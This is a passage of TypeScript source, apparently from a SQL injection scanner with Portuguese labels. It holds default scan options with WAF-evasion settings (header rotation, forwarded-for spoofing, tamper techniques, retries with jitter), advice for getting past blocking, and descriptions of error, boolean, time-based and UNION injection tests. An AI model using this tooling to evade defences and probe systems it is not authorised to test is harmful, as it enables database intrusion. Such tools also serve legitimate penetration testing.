      `WAF/firewall detectado: ${report.waf.join(', ')}. ${report.blocked} requisicao(oes) foram bloqueadas e refeitas com variantes de evasao.`,
    )
  }
  if (report.blocked > 0 && report.findings.length === 0) {
    report.notes.push(
      'Todas as respostas pareceram bloqueio. Aumente o intervalo, ative mais tecnicas de tamper ou reduza a taxa de requisicoes.',
    )
  }
  return report
}

export const DEFAULT_OPTIONS: ScanOptions = {
  method: 'GET',
  extraParams: [],
  tests: ['aspas', 'erro', 'booleano', 'tempo', 'union'],
  timeoutMs: 10000,
  proxyPrefix: '',
  maxColumns: 10,
  transport: 'auto',
  proxyUrl: 'http://127.0.0.1:8787/proxy',
  bypass: {
    enabled: true,
    rotateHeaders: true,
    forwardedFor: true,
    tamper: ['comentarios', 'case'],
    retryOnBlock: true,
    maxRetries: 2,
    delayMs: 250,
    jitterMs: 400,
    respectRetryAfter: true,
  },
}

export const TIPOS: { id: SqliType; label: string; descricao: string }[] = [
  { id: 'aspas', label: 'Aspas / aspas duplas', descricao: 'Verifica se a aspa quebra a consulta e provoca erro do banco.' },
  { id: 'erro', label: 'Baseado em erro', descricao: 'Detecta mensagens de MySQL, PostgreSQL, Oracle, SQL Server, SQLite e DB2.' },
  { id: 'booleano', label: 'Baseado em booleano', descricao: 'Compara respostas TRUE/FALSE (AND 1=1 / AND 1=2).' },
  { id: 'tempo', label: 'Baseado em tempo', descricao: 'Usa SLEEP/pg_sleep/WAITFOR para medir atraso do banco.' },
  { id: 'union', label: 'UNION / colunas', descricao: 'Descobre o numero de colunas via ORDER BY e valida UNION SELECT NULL.' },
]
